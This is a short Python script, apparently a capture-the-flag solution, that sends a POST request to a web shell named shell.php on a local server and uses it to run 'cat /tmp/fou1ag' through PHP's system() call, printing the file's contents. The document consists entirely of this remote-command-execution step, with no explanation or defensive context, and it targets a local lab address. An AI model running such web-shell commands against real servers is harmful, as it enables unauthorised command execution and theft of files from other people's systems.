import requests

url = "http://127.0.0.1:9321/"

# 读取 /tmp/fou1ag
print("[*] 读取 /tmp/fou1ag:")
r = requests.post(url + "shell.php", data={"cmd": "system('cat /tmp/fou1ag');"})
print(r.text)